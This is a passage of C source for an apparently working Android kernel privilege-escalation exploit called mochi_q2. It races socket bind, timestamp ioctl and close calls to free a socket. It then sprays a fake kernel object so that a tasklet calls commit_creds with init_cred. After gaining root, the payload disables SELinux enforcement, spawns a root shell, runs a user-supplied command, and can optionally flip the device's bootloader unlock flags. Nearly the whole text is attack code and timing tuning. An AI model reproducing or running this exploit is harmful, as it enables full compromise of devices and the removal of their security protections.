		return "/data/local/tmp/q2devinfo";
	return NULL;
}

static void run_devinfo(void)
{
	const char *tool = devinfo_tool();
	pid_t p;
	int st = 0;

	if (!tool) {
		LOG("[!] q2devinfo not found (libq2devinfo.so next to this "
		    "binary or /data/local/tmp/q2devinfo)\n");
		return;
	}
	LOG("[*] devinfo: %s --auto --set-unlocked --write\n", tool);
	p = fork();
	if (p == 0) {
		int nul = open("/dev/null", O_RDONLY);

		setsid();
		if (nul >= 0) {
			dup2(nul, 0);
			close(nul);
		}
		execl(tool, tool, "--auto", "--set-unlocked", "--write", NULL);
		_exit(1);
	}
	if (p > 0)
		waitpid(p, &st, 0);
	LOG("[*] devinfo exit=%d -- reboot to fastboot and check "
	    "'Device unlocked'\n", WIFEXITED(st) ? WEXITSTATUS(st) : -1);
}
#endif /* MOCHI_DEVINFO */

static void root_payload(void)
{
	int fd;

	LOG("[+] uid=%d euid=%d -- root\n", getuid(), geteuid());
	fd = open("/sys/fs/selinux/enforce", O_WRONLY);
	if (fd >= 0) {
		ssize_t r = write(fd, "0", 1);

		(void)r;
		close(fd);
		LOG("[+] setenforce 0 attempted\n");
	} else {
		LOG("[!] open enforce errno=%d\n", errno);
	}
#ifdef MOCHI_DEVINFO
	if (g_devinfo)
		run_devinfo();
#endif
	if (!g_noshell)
		spawn_root_shell();
	if (g_run_cmd) {
		pid_t p = fork();

		if (p == 0) {
			setsid();
			execl("/system/bin/sh", "sh", "-c", g_run_cmd, NULL);
			_exit(1);
		}
	}
	for (;;) {
		LOG("[hb] alive pid=%d uid=%d\n", getpid(), getuid());
		sleep(60);
	}
}

/* ------------------------------------------------------------------ */
/* fake page                                                           */
/* ------------------------------------------------------------------ */

static void tp_put(size_t off, const void *src, size_t n)
{
	size_t g = off % SLOT_SIZE;
	size_t i;

	for (i = 0; i < n; i++)
		g_tpl[(g + i) % SLOT_SIZE] = ((const unsigned char *)src)[i];
}

static void tp_u16(size_t off, uint16_t v)
{
	tp_put(off, &v, 2);
}

static void tp_u32(size_t off, uint32_t v)
{
	tp_put(off, &v, 4);
}

static void tp_u64(size_t off, uint64_t v)
{
	tp_put(off, &v, 8);
}

static void build_fake(unsigned char *p, size_t len)
{
	size_t i;

	memset(g_tpl, 0, sizeof(g_tpl));

	/* tasklet over the first 0x28 bytes of the sock */
	tp_u64(0x08, 1);			/* SCHED */
	tp_u64(0x10, 0);			/* count, family 0 */
	tp_u64(0x18, g_kbase + OFF_COMMIT_CREDS);
	tp_u64(0x20, g_kbase + OFF_INIT_CRED);

	/* struct sock fields used after the free */
	tp_u64(SK_PROT, g_kbase + OFF_UDP_PROT);
	tp_u64(SK_FLAGS, 0);
	tp_u64(SK_RXQ, g_kbase + OFF_UEVENT_HELPER);
	tp_u64(SK_RXQ + 8, g_kbase + OFF_UEVENT_HELPER);
	tp_u32(SK_RXQ + 0x10, 0);		/* qlen */
	tp_u32(SK_SLOCK, 0);
	tp_u32(SK_RMEM, 0);
	tp_u32(SK_FWD, 0x7fffffff);
	tp_u32(0x100, 0);
	tp_u32(SK_RCVBUF, 0x7fffffff);
	tp_u32(SK_FILTER, 0);
	tp_u64(SK_SECURITY, g_kbase + OFF_INIT_CRED);
	tp_u64(SK_DR, g_kbase + OFF_TASKLET_SCHED);
	tp_u16(INET_CMSG_FLAGS, 0);

	for (i = 0; i < len; i++)
		p[i] = g_tpl[i % SLOT_SIZE];
}

/* ------------------------------------------------------------------ */
/* sockets / reclaim                                                   */
/* ------------------------------------------------------------------ */

static long ctl_send_blocking(int fd, const void *ctl, size_t len)
{
	struct msghdr mh;
	struct iovec iov;
	char c = 'X';

	memset(&mh, 0, sizeof(mh));
	iov.iov_base = &c;
	iov.iov_len = 1;
	mh.msg_iov = &iov;
	mh.msg_iovlen = 1;
	mh.msg_control = (void *)ctl;
	mh.msg_controllen = len;
	return sendmsg(fd, &mh, MSG_NOSIGNAL);
}

static int make_ctl_pair(int *snd, int *rcv)
{
	struct timeval tv;
	int sv[2];
	int sz = 4096;

	if (socketpair(AF_UNIX, SOCK_STREAM, 0, sv) != 0)
		return -1;
	setsockopt(sv[0], SOL_SOCKET, SO_SNDBUF, &sz, sizeof(sz));
	setsockopt(sv[1], SOL_SOCKET, SO_RCVBUF, &sz, sizeof(sz));
	/* The closer's sendmsg is supposed to block while it holds the
	 * control buffer, then be released by the peer shutdown.  If the
	 * shutdown is missed the thread would sit in the kernel forever:
	 * bound the hold so a missed release costs one timeout, not a
	 * closer thread.  20ms is far beyond the 150us close sweep. */
	tv.tv_sec = 0;
	tv.tv_usec = 20000;
	setsockopt(sv[0], SOL_SOCKET, SO_SNDTIMEO, &tv, sizeof(tv));
	*snd = sv[0];
	*rcv = sv[1];
	return 0;
}

static void prime_ctl_pair(int snd)
{
	char b[4096];
	int fl = fcntl(snd, F_GETFL, 0);
	int n = 0;

	memset(b, 'P', sizeof(b));
	fcntl(snd, F_SETFL, fl | O_NONBLOCK);
	while (send(snd, b, sizeof(b), MSG_NOSIGNAL) > 0 && n++ < 64)
		;
	fcntl(snd, F_SETFL, fl & ~O_NONBLOCK);
}

static int attach_hold_filter(int fd, int n)
{
	struct sock_filter *ins;
	struct sock_fprog prog;
	int i, r;

	if (n < 1)
		return 0;
	if (n > 4095)
		n = 4095;
	ins = malloc(((size_t)n + 1) * sizeof(*ins));
	if (!ins)
		return -1;
	for (i = 0; i < n; i++) {
		ins[i].code = BPF_ALU | BPF_DIV | BPF_K;
		ins[i].jt = 0;
		ins[i].jf = 0;
		ins[i].k = 3;
	}
	ins[n].code = BPF_RET | BPF_K;
	ins[n].jt = 0;
	ins[n].jf = 0;
	ins[n].k = 0xffff;
	prog.len = (unsigned short)(n + 1);
	prog.filter = ins;
	r = setsockopt(fd, SOL_SOCKET, SO_ATTACH_FILTER, &prog,
		       sizeof(prog));
	free(ins);
	return r;
}

static int make_tx_socket(void)
{
	int fd = socket(AF_INET, SOCK_DGRAM, 0);
	struct sockaddr_in sa;
	struct timeval tv;
	int sz = 4 * 1024 * 1024;

	if (fd < 0)
		return -1;
	setsockopt(fd, SOL_SOCKET, SO_SNDBUF, &sz, sizeof(sz));
	/* A burst that waits on wmem must never park the whole loop.  The
	 * packets are either accepted or dropped; a short train is a miss,
	 * not a reason to block forever. */
	tv.tv_sec = 0;
	tv.tv_usec = 20000;
	setsockopt(fd, SOL_SOCKET, SO_SNDTIMEO, &tv, sizeof(tv));
	memset(&sa, 0, sizeof(sa));
	sa.sin_family = AF_INET;
	sa.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
	if (bind(fd, (struct sockaddr *)&sa, sizeof(sa)) != 0)
		LOG("[!] tx bind errno=%d\n", errno);
	return fd;
}

/* ------------------------------------------------------------------ */
/* race threads                                                        */
/* ------------------------------------------------------------------ */

static volatile int b_fd = -1, b_go, b_done, b_ret;
static volatile uint64_t b_delay;
static volatile uint64_t b_cycles;

static void *binder_worker(void *arg)
{
	int last = 0;

	(void)arg;
	pin_cpu(BINDER_CPU);
	for (;;) {
		int fd;
		uint64_t d, bt0;
		struct sockaddr_in sa;

		while (b_go == last)
			__asm__ volatile("nop" ::: "memory");
		last = b_go;
		fd = b_fd;
		d = b_delay;
		memset(&sa, 0, sizeof(sa));
		sa.sin_family = AF_INET;
		sa.sin_addr.s_addr = htonl(INADDR_ANY);
		sa.sin_port = 0;
		if (d)
			spin_ns(d);
		bt0 = rd_cnt();
		b_ret = bind(fd, (struct sockaddr *)&sa, sizeof(sa));
		b_cycles = rd_cnt() - bt0;
		__sync_synchronize();
		b_done = last;
	}
	return NULL;
}

static long ts_race(int fd, int mode)
{
	if (mode & 1) {
		int one = 1;

		return setsockopt(fd, SOL_SOCKET, SO_TIMESTAMPNS, &one,
				  sizeof(one));
	} else {
		struct timespec ts;

		return ioctl(fd, SIOCGSTAMPNS, &ts);
	}
}

struct closer {
	int fd;
	int ctl;
	uint64_t delay_ns;
	volatile int go;
	volatile int seen;
	volatile int closed;
	volatile int ctl_done;
	volatile long ctl_ret;
	volatile int ctl_err;
	volatile uint64_t closed_ts;
};

static struct closer g_cw[NCLOSER];
static volatile int g_cw_ready;

static void *closer_worker(void *arg)
{
	int idx = (int)(intptr_t)arg;
	struct closer *c = &g_cw[idx];
	int seen = 0;

	pin_cpu(CLOSER_CPU0 + (idx & 1));
	__sync_fetch_and_add(&g_cw_ready, 1);
	for (;;) {
		int fd, ctl;
		uint64_t d;

		while (c->go == seen)
			__asm__ volatile("nop" ::: "memory");
		seen = c->go;
		fd = c->fd;
		ctl = c->ctl;
		d = c->delay_ns;
		if (d)
			spin_ns(d);
		close(fd);
		c->closed_ts = rd_cnt();
		if (g_xfd >= 0)
			syscall(__NR_fsetxattr, g_xfd, "user.q2", g_page,
				(size_t)PAGE_LEN, 0);
		__sync_synchronize();
		c->closed = seen;
		errno = 0;
		c->ctl_ret = ctl_send_blocking(ctl, g_page, g_ctl_len);
		c->ctl_err = errno;
		__sync_synchronize();
		c->ctl_done = seen;
	}
	return NULL;
}

struct drain_arg {
	int fd;
	int cpu;
};

static void *drain_worker(void *arg)
{
	struct drain_arg *a = arg;

	pin_cpu(a->cpu);
	ctl_send_blocking(a->fd, g_page, g_ctl_len);
	return NULL;
}

/* ------------------------------------------------------------------ */
/* groom                                                               */
/* ------------------------------------------------------------------ */

static int groom_victim(int *vic_out)
{
	static int pool[GROOM_MAX];
	int i, n = 0, victim;

	if (g_groom_n > GROOM_MAX)
		g_groom_n = GROOM_MAX;
	for (i = 0; i < g_groom_n; i++) {
		pool[i] = socket(AF_INET, SOCK_DGRAM, 0);
		if (pool[i] < 0)
			break;
		n++;
	}
	if (n < 64)
		goto fail;
	victim = pool[n - 1 - (n / 8)];
	for (i = 0; i < n; i++)
		if (pool[i] != victim)
			close(pool[i]);
	*vic_out = victim;
	return 0;
fail:
	for (i = 0; i < n; i++)
		close(pool[i]);
	return -1;
}

/* Measure both syscalls without the race.  Attempt 0 measures them while
 * itself racing, and that contended number skewed the first auto-tune:
 * 32us ioctl against a 6-8us steady state, which pushed the whole bind
 * sweep into the losing half.  Min of 16 fresh sockets is the stable
 * figure the sweep has to start from. */
static void calibrate_bind_window(void)
{
	uint64_t bmin = UINT64_MAX, tmin = UINT64_MAX;
	uint64_t span, step, base;
	int i;

	for (i = 0; i < 16; i++) {
		struct sockaddr_in sa;
		struct timespec ts;
		uint64_t a, d;
		int fd = socket(AF_INET, SOCK_DGRAM, 0);

		if (fd < 0)
			break;
		memset(&sa, 0, sizeof(sa));
		sa.sin_family = AF_INET;
		sa.sin_addr.s_addr = htonl(INADDR_ANY);
		a = rd_cnt();
		if (bind(fd, (struct sockaddr *)&sa, sizeof(sa)) == 0) {
			d = rd_cnt() - a;
			if (d < bmin)
				bmin = d;
		}
		a = rd_cnt();
		ioctl(fd, SIOCGSTAMPNS, &ts);
		d = rd_cnt() - a;
		if (d < tmin)
			tmin = d;
		close(fd);
	}
	if (bmin == UINT64_MAX || tmin == UINT64_MAX) {
		LOG("[!] bind cal failed; keeping pinned sweep\n");
		return;
	}
	g_bind_cal_ns = ticks_ns(bmin);
	g_ts_cal_ns = ticks_ns(tmin);
	/* The flag store sits at the END of bind, and the ioctl's RMW is
	 * roughly half way through its own syscall.  So the ioctl has to
	 * START about (bind - ioctl/2) after the bind, and the sweep walks
	 * that offset.  A fresh-socket measurement is a lower bound on both
	 * numbers; the live bt/tt minima at attempt 9 replace it. */
	span = g_bind_cal_ns + g_ts_cal_ns;
	if (span < 12000)
		span = 12000;
	if (span > 60000)
		span = 60000;
	step = span / g_bind_period;
	if (!step)
		step = 1;
	base = g_bind_cal_ns > g_ts_cal_ns / 2 ?
	       g_bind_cal_ns - g_ts_cal_ns / 2 : 0;
	g_bind_base_ns = base;
	g_bind_step_ns = step;
	g_bind_delay_ns = 0;
	LOG("[*] bind auto: bind=%lluns ts=%lluns base=%lluns step=%lluns "
	    "span=%lluns (first pass; retuned from live bt/tt)\n",
	    (unsigned long long)g_bind_cal_ns,
	    (unsigned long long)g_ts_cal_ns,
	    (unsigned long long)g_bind_base_ns,
	    (unsigned long long)g_bind_step_ns,
	    (unsigned long long)span);
}

/* Re-aim the bind sweep from what the race actually costs.  Attempt 0 is
 * excluded: it runs with the calibration packet train still cold, and its
 * ioctl is the contended one that produced the 32us figure in 1.2.8. */
static void retune_bind_window(void)
{
	uint64_t ts, span, step, base;

	if (!g_bind_auto || g_bt_min == UINT64_MAX || g_tt_min == UINT64_MAX)
		return;
	ts = g_tt_min;
	/* Cover the bind duration spread plus one ioctl: that is the real
	 * uncertainty of where the store lands. */
	span = (g_bt_max - g_bt_min) + ts;
	if (span < ts * 2)
		span = ts * 2;
	if (span < 12000)
		span = 12000;
	if (span > 60000)
		span = 60000;
	step = span / g_bind_period;
	if (!step)
		step = 1;
	base = g_bt_min > ts / 2 ? g_bt_min - ts / 2 : 0;
	g_bind_base_ns = base;
	g_bind_step_ns = step;
	LOG("[*] bind retune: bt=%llu..%lluns ts=%lluns base=%lluns step=%lluns "
	    "span=%lluns\n",
	    (unsigned long long)g_bt_min, (unsigned long long)g_bt_max,
	    (unsigned long long)ts, (unsigned long long)base,
	    (unsigned long long)step, (unsigned long long)span);
}

/* ------------------------------------------------------------------ */
/* one attempt                                                         */
/* ------------------------------------------------------------------ */

static int g_win;
static ssize_t g_tx_len = 1024;
static unsigned char *g_tx;

/* A train of datagrams, not one.  Each message runs its own loopback RX
 * softirq inside ___sys_sendmsg, so the attempt offers the closer B
 * separate filter windows instead of one.  The close delay then only has
 * to land somewhere inside the train, which is what the 0..600us sweep
 * covers.  sendmmsg keeps the whole train in one syscall, so nothing can
 * reschedule between packets.
 */
static int burst_send(int fd, int port, int n)
{
	struct mmsghdr mm[BURST_MAX];
	struct iovec iov[BURST_MAX];
	struct sockaddr_in dst;
	int i;

	memset(&dst, 0, sizeof(dst));
	dst.sin_family = AF_INET;
	dst.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
	dst.sin_port = htons(port);
	if (n > BURST_MAX)
		n = BURST_MAX;
	if (n < 1)
		n = 1;
	for (i = 0; i < n; i++) {
		iov[i].iov_base = g_tx;
		iov[i].iov_len = (size_t)g_tx_len;
		memset(&mm[i], 0, sizeof(mm[i]));
		mm[i].msg_hdr.msg_name = &dst;
		mm[i].msg_hdr.msg_namelen = sizeof(dst);
		mm[i].msg_hdr.msg_iov = &iov[i];
		mm[i].msg_hdr.msg_iovlen = 1;
	}
	return sendmmsg(fd, mm, (unsigned int)n, 0);
}

static int do_attempt(int i, int txfd)
{
	int victim = -1, ctl_fd = -1, ctl_peer = -1;
	int bret, port, rooted = 0, serr = 0;
	struct sockaddr_in sa;
	socklen_t sl;
	uint64_t bn, d, t0, tb0, tbdur, tend, lim;
	uint64_t tt0, tt1, bcal, tcal;
	uint64_t g0, g1, cw0, cw1;
	struct closer *c;
	ssize_t sr;
	int mode;

	g0 = rd_cnt();
	if (groom_victim(&victim) != 0)
		return 0;
	if (g_filt > 0) {
		if (attach_hold_filter(victim, g_filt) != 0 && i < 4)
			LOG("[!] filter attach errno=%d\n", errno);
	}
	if (make_ctl_pair(&ctl_fd, &ctl_peer) != 0) {
		close(victim);
		return 0;
	}
	prime_ctl_pair(ctl_fd);
	g1 = rd_cnt();

	bn = g_bind_base_ns +
	     (uint64_t)(i % (int)g_bind_period) * g_bind_step_ns;
	b_fd = victim;
	b_delay = g_bind_delay_ns;
	__sync_synchronize();
	b_go++;
	int seq = b_go;
	if (bn)
		spin_ns(bn);
	mode = g_ts_mode == 2 ? (i & 1) : (g_ts_mode & 1);
	tt0 = rd_cnt();
	ts_race(victim, mode);
	tt1 = rd_cnt();
	t0 = rd_cnt();
	lim = ns_ticks(5000000ULL);
	while (b_done != seq && rd_cnt() - t0 < lim)
		__asm__ volatile("nop" ::: "memory");
	bret = b_ret;
	if (bret != 0) {
		shutdown(ctl_peer, SHUT_RDWR);
		close(ctl_peer);
		close(ctl_fd);
		close(victim);
		return 0;
	}

	bcal = b_cycles;
	tcal = tt1 - tt0;
	{
		uint64_t btns = ticks_ns(bcal), ttns = ticks_ns(tcal);

		/* Attempt 0 runs against a cold train and its ioctl is the
		 * contended one; the steady state starts at attempt 1. */
		if (i > 0) {
			if (btns < g_bt_min)
				g_bt_min = btns;
			if (btns > g_bt_max)
				g_bt_max = btns;
			if (ttns < g_tt_min)
				g_tt_min = ttns;
		}
	}
	if (i == 9)
		retune_bind_window();

	sl = sizeof(sa);
	if (getsockname(victim, (struct sockaddr *)&sa, &sl) != 0) {
		shutdown(ctl_peer, SHUT_RDWR);
		close(ctl_peer);
		close(ctl_fd);
		close(victim);
		return 0;
	}
	port = ntohs(sa.sin_port);

	c = &g_cw[i % NCLOSER];
	/* Golden-ratio permutation: the close phase has to be independent
	 * of the bind phase, otherwise i%4096 and i%period lock together
	 * and most (bind, close) pairs are never tried. */
	if (g_close_period)
		d = g_close_base_ns +
		    ((uint64_t)(uint32_t)i * 2654435761u % g_close_period) *
			    g_close_step_ns;
	else
		d = g_close_base_ns;
	/* Calibration attempt: the train has to run against a live victim.
	 * At delay 0 the closer can close the socket before the first
	 * datagram and the measured train would be the dead-port path. */
	if (i == 0 && g_close_auto)
		d = 1000000ULL;
	c->fd = victim;
	c->ctl = ctl_fd;
	c->delay_ns = d;
	c->closed = 0;
	__sync_synchronize();
	c->go++;

	tb0 = rd_cnt();
	sr = burst_send(txfd, port, g_burst);
	if (sr < 0)
		serr = errno;
	tend = rd_cnt();
	tbdur = tend - tb0;

	/* The train length sets how much of the delay sweep can win.  Size
	 * the sweep from the measured train once, then leave it alone: the
	 * first attempt is the only place the timing is known before the
	 * loop runs, and g_close_period is read fresh every attempt. */
	if (i == 0) {
		g_burst_ns = tbdur;
		if (g_close_auto && g_close_step_ns) {
			uint64_t want = (tbdur + tbdur / 2) / g_close_step_ns;

			if (want < 64)
				want = 64;
			if (want > 200000)
				want = 200000;
			g_close_period = want;
		}
		LOG("[*] train=%lluns sweep=%lluns (%llu x %lluns) burst=%d\n",
		    (unsigned long long)tbdur,
		    (unsigned long long)((g_close_period - 1) * g_close_step_ns),
		    (unsigned long long)g_close_period,
		    (unsigned long long)g_close_step_ns, g_burst);
	}

	/* commit_creds runs inline at the tail of sendmmsg, so a win is
	 * already visible when the train returns unless the close landed on
	 * the last packet.  A 2ms poll here cost more than the groom and the
	 * filter attach together; 150us covers the tail and the rest is
	 * checked after teardown. */
	t0 = rd_cnt();
	lim = ns_ticks(150000ULL);
	while (rd_cnt() - t0 < lim) {
		if (geteuid() == 0) {
			rooted = 1;
			break;
		}
	}
	if (geteuid() == 0)
		rooted = 1;

	if (rooted) {
		g_win = 1;
		LOG("[+] Q2ROOT WIN attempt=%d port=%d sr=%zd ctl=%ld "
		    "uid=%d euid=%d\n", i, port, sr, c->ctl_ret,
		    getuid(), geteuid());
		return 1;
	}

	/* release the closer and its control buffer */
	cw0 = rd_cnt();
	shutdown(ctl_peer, SHUT_RDWR);
	close(ctl_peer);
	t0 = rd_cnt();
	lim = ns_ticks(100000000ULL);
	while (c->ctl_done != c->go && rd_cnt() - t0 < lim)
		__asm__ volatile("nop" ::: "memory");
	cw1 = rd_cnt();
	if (c->ctl_done != c->go)
		LOG("[!] closer %d did not release\n", i % NCLOSER);
	/* The closer has returned from sendmsg, so the held page is gone and
	 * the receiving side of the pair is safe to drop.  Leaking one fd per
	 * attempt pins both the socket and its optmem budget. */
	close(ctl_fd);
	/* A close that landed on the last packet can finish the tasklet
	 * just after the grace spin; check once more before spending the
	 * groom on a new victim. */
	if (geteuid() == 0) {
		g_win = 1;
		LOG("[+] Q2ROOT WIN attempt=%d (late) uid=%d euid=%d\n",
		    i, getuid(), geteuid());
		return 1;
	}
	if (i < 8 || (i % 512) == 0) {
		long rel = c->closed ? (long)((int64_t)c->closed_ts -
					      (int64_t)tend) : 0;
		uint64_t ms = mono_ms() - g_loop_t0_ms;
		unsigned long long rate = ms ? (unsigned long long)i * 1000ULL / ms : 0;

		LOG("[*] attempt=%d port=%d sr=%zd se=%d ctl=%ld cerr=%d bd=%llu cd=%llu "
		    "bt=%lluns tt=%lluns gr=%lluus cw=%lluus rel=%ldns rate=%llu/s uid=%d\n",
		    i, port, sr, serr, c->ctl_ret, c->ctl_err,
		    (unsigned long long)bn,
		    (unsigned long long)d, (unsigned long long)ticks_ns(bcal),
		    (unsigned long long)ticks_ns(tcal),
		    (unsigned long long)(ticks_ns(g1 - g0) / 1000),
		    (unsigned long long)(ticks_ns(cw1 - cw0) / 1000),
		    rel, rate, getuid());
	}
	return 0;
}

/* ------------------------------------------------------------------ */
/* main                                                                */
/* ------------------------------------------------------------------ */

static void usage(void)
{
	LOG("usage: mochi_q2 [-k hex] [-b build] [-l log] "
	    "[-a attempts]\n"
	    "       [-n groom_n] [-f filt] [-c cmd] [-N] [-p]\n"
	    "       [-x pressure]  spinner threads per racer CPU; forces\n"
	    "       preemption inside the flag read-modify-write\n"
#ifdef MOCHI_DEVINFO
	    "       [-u]  write the devinfo unlock flags after root\n"
#endif
	    "       [-B burst] [-C close_base_ns] [-S close_step_ns] "
	    "[-P close_period]\n"
	    "       [-U bind_step_ns] [-V bind_period] [-W bind_base_ns]\n"
	    "       [-p]  preflight only: build, optmem, filter, sockets\n"
	    "       -P also pins the sweep; without it the sweep is sized\n"
	    "       from the measured packet train at attempt 0\n"
	    "       -U/-W pin the bind sweep; by default it is centered on\n"
	    "       the bind/ioctl durations measured at attempt 0\n"
	    "       -t is accepted for old scripts and ignored; the ioctl\n"
	    "       path is the only one that can race the bind\n");
}

int main(int argc, char **argv)
{
	char build[PROP_VALUE_MAX] = {0};
	const char *build_arg = NULL;
	const char *log_path = NULL;
	int ts_req = 0;
	int i, txfd, dr;
	struct rlimit rl;
	uint64_t optmem;
	long ncpu;

	setvbuf(stdout, NULL, _IONBF, 0);
	signal(SIGHUP, SIG_IGN);
	signal(SIGPIPE, SIG_IGN);
	pin_cpu(MAIN_CPU);

	for (i = 1; i < argc; i++) {
		if (!strcmp(argv[i], "-k") && i + 1 < argc)
			g_kbase = strtoull(argv[++i], NULL, 16);
		else if (!strcmp(argv[i], "-b") && i + 1 < argc)
			build_arg = argv[++i];
		else if (!strcmp(argv[i], "-l") && i + 1 < argc)
			log_path = argv[++i];
		else if (!strcmp(argv[i], "-a") && i + 1 < argc)
			g_attempts = atoi(argv[++i]);
		else if (!strcmp(argv[i], "-n") && i + 1 < argc)
			g_groom_n = atoi(argv[++i]);
		else if (!strcmp(argv[i], "-f") && i + 1 < argc)
			g_filt = atoi(argv[++i]);
		else if (!strcmp(argv[i], "-t") && i + 1 < argc)
			ts_req = atoi(argv[++i]);
		else if (!strcmp(argv[i], "-B") && i + 1 < argc)
			g_burst = atoi(argv[++i]);
		else if (!strcmp(argv[i], "-C") && i + 1 < argc)
			g_close_base_ns = strtoull(argv[++i], NULL, 0);
		else if (!strcmp(argv[i], "-S") && i + 1 < argc)
			g_close_step_ns = strtoull(argv[++i], NULL, 0);
		else if (!strcmp(argv[i], "-P") && i + 1 < argc) {
			g_close_period = strtoull(argv[++i], NULL, 0);
			g_close_auto = 0;
		}
		else if (!strcmp(argv[i], "-U") && i + 1 < argc) {
			g_bind_step_ns = strtoull(argv[++i], NULL, 0);
			g_bind_auto = 0;
		}
		else if (!strcmp(argv[i], "-V") && i + 1 < argc)
			g_bind_period = strtoull(argv[++i], NULL, 0);
		else if (!strcmp(argv[i], "-W") && i + 1 < argc) {
			g_bind_base_ns = strtoull(argv[++i], NULL, 0);
			g_bind_auto = 0;
		}
		else if (!strcmp(argv[i], "-c") && i + 1 < argc)
			g_run_cmd = argv[++i];
		else if (!strcmp(argv[i], "-N"))
			g_noshell = 1;
		else if (!strcmp(argv[i], "-p"))
			g_probe_only = 1;
		else if (!strcmp(argv[i], "-u")) {
#ifdef MOCHI_DEVINFO
			g_devinfo = 1;
#else
			LOG("[-] -u: devinfo writer is not part of "
			    "Rootbeer-Mochi\n");
			return 2;
#endif
		}
		else if (!strcmp(argv[i], "-q"))
			g_quiet = 1;
		else if (!strcmp(argv[i], "-x") && i + 1 < argc)
			g_spread = atoi(argv[++i]);
		else if (!strcmp(argv[i], "-h") || !strcmp(argv[i], "--help")) {
			usage();
			return 0;
		}
	}

	if (!log_path) {
		const char *t = getenv("TMPDIR");

		log_path = (t && *t) ? "/data/local/tmp/q2root.log"
				     : "/data/local/tmp/q2root.log";
	}
	/* The sweep is indexed modulo these; a zero from the command line
	 * would divide by zero inside the attempt. */
	if (!g_close_period)
		g_close_period = 1;
	if (!g_bind_period)
		g_bind_period = 1;
	if (g_burst < 1)
		g_burst = 1;
	if (g_burst > BURST_MAX)
		g_burst = BURST_MAX;
	open_log(log_path);
	if (ts_req) {
		LOG("[*] -t %d ignored: SO_TIMESTAMPNS takes lock_sock and "
		    "serializes after the bind; SIOCGSTAMPNS is the only "
		    "lock-free timestamp touch\n", ts_req);
	}

	pin_cpu(MAIN_CPU);
	g_freq = rd_cntfrq();
	ncpu = sysconf(_SC_NPROCESSORS_ONLN);
	if (g_spread > 0) {
		int cpus[2];
		int n = 0;

		cpus[n++] = MAIN_CPU;
#ifdef BINDER_CPU
		if (BINDER_CPU != MAIN_CPU)
			cpus[n++] = BINDER_CPU;
#endif
		for (int ci = 0; ci < n; ci++) {
			for (int k = 0; k < g_spread; k++) {
				pthread_t t;

				if (pthread_create(&t, NULL, pressure_worker,
						   (void *)(intptr_t)cpus[ci]) == 0)
					pthread_detach(t);
			}
		}
		LOG("[*] pressure: %d thread(s) per racer CPU (preempt the RMW)\n",
		    g_spread);
	}
	LOG("[*] Mochi!\n");
	LOG("[*] mochi_q2 pid=%d uid=%d ncpu=%ld cntfrq=%llu\n",
	    getpid(), getuid(), ncpu, (unsigned long long)g_freq);

	__system_property_get("ro.build.version.incremental", build);
	LOG("[*] build=%s\n", build[0] ? build : "(unknown)");
	if (build_arg)
		LOG("[*] build override=%s\n", build_arg);
	else if (build[0] && strcmp(build, TARGET_BUILD) != 0 &&
		 strcmp(build, TARGET_BUILD_2) != 0) {
		LOG("[-] build is not " TARGET_BUILD " / " TARGET_BUILD_2
		    "; pass -b to force\n");
		return 1;
	}

	/* control-buffer size: optmem_max decides coverage */
	{
		int f = open("/proc/sys/net/core/optmem_max", O_RDONLY);
		char b[64] = {0};

		if (f >= 0) {
			ssize_t r = read(f, b, sizeof(b) - 1);

			(void)r;
			close(f);
		}
		optmem = strtoull(b, NULL, 10);
		if (!optmem)
			optmem = 20480;
		g_ctl_len = optmem > (uint64_t)PAGE_LEN ? PAGE_LEN
							: optmem - 1;
		LOG("[*] optmem_max=%llu ctl_len=%zu slots=%zu/%d\n",
		    (unsigned long long)optmem, g_ctl_len,
		    (g_ctl_len + SLOT_SIZE - 1) / SLOT_SIZE,
		    PAGE_LEN / SLOT_SIZE);
		if (g_ctl_len <= 16384) {
			LOG("[-] ctl_len too small to hit order-3\n");
			return 1;
		}
	}

	g_page = malloc(PAGE_LEN);
	g_tx = malloc((size_t)g_tx_len);
	if (!g_page || !g_tx) {
		LOG("[-] malloc failed\n");
		return 1;
	}
	memset(g_tx, 'A', (size_t)g_tx_len);

	if (!g_kbase) {
		LOG("[*] leaking KASLR (tracefs primary)\n");
		g_kbase = kaslr_leak_auto();
		if (!g_kbase) {
			LOG("[-] no KASLR base; run under adb shell or pass "
			    "-k <runtime _text>\n");
			return 1;
		}
	}
	LOG("[+] kbase=%016llx commit_creds=%016llx init_cred=%016llx "
	    "tasklet=%016llx\n", (unsigned long long)g_kbase,
	    (unsigned long long)(g_kbase + OFF_COMMIT_CREDS),
	    (unsigned long long)(g_kbase + OFF_INIT_CRED),
	    (unsigned long long)(g_kbase + OFF_TASKLET_SCHED));

	build_fake(g_page, PAGE_LEN);
	*(uint64_t *)(g_page + 0) = g_ctl_len;	/* cmsg_len */
	*(uint32_t *)(g_page + 8) = 5;		/* unknown level */
	*(uint32_t *)(g_page + 12) = 0;		/* type */

	/* xattr primer: own file in TMPDIR, else /data/local/tmp.
	 *
	 * The syscall return value is irrelevant.  setxattr(2) allocates
	 * kvmalloc(32768), copies the fake in, and frees it again before
	 * returning, whatever the filesystem or SELinux decides about the
	 * attribute.  That alloc/copy/free is the spray; the control buffer
	 * that follows reuses the same order-3 block and keeps it alive.
	 */
	{
		const char *t = getenv("TMPDIR");
		char path[256];
		int fd;

		if (t && *t)
			snprintf(path, sizeof(path), "%s/.q2x", t);
		else
			snprintf(path, sizeof(path), "/data/local/tmp/.q2x");
		fd = open(path, O_RDWR | O_CREAT | O_TRUNC, 0600);
		if (fd < 0) {
			LOG("[!] xattr file %s errno=%d\n", path, errno);
		} else {
			long r = syscall(__NR_fsetxattr, fd, "user.q2",
					 g_page, (size_t)PAGE_LEN, 0);

			if (r != 0)
				LOG("[*] xattr spray r=%ld errno=%d (%s); "
				    "allocation already done\n", r, errno,
				    strerror(errno));
			else
				LOG("[+] xattr spray ok (%s)\n", path);
			g_xfd = fd;
		}
	}

	rl.rlim_cur = rl.rlim_max = 1 << 20;
	if (setrlimit(RLIMIT_NOFILE, &rl) != 0) {
		rl.rlim_cur = rl.rlim_max = 4096;
		setrlimit(RLIMIT_NOFILE, &rl);
	}

	/* A silent SO_ATTACH_FILTER failure would leave every attempt with
	 * no RX window at all, so prove the program compiles on a throwaway
	 * socket and shrink it until the kernel accepts it. */
	{
		int pf = socket(AF_INET, SOCK_DGRAM, 0);
		int want = g_filt;

		if (pf >= 0 && want > 0) {
			int e = 0;

			while (want > 63) {
				if (attach_hold_filter(pf, want) == 0)
					break;
				e = errno;
				want /= 2;
			}
			if (want > 63)
				LOG("[*] hold filter attached ok insns=%d\n",
				    want);
			else
				LOG("[!] hold filter rejected errno=%d "
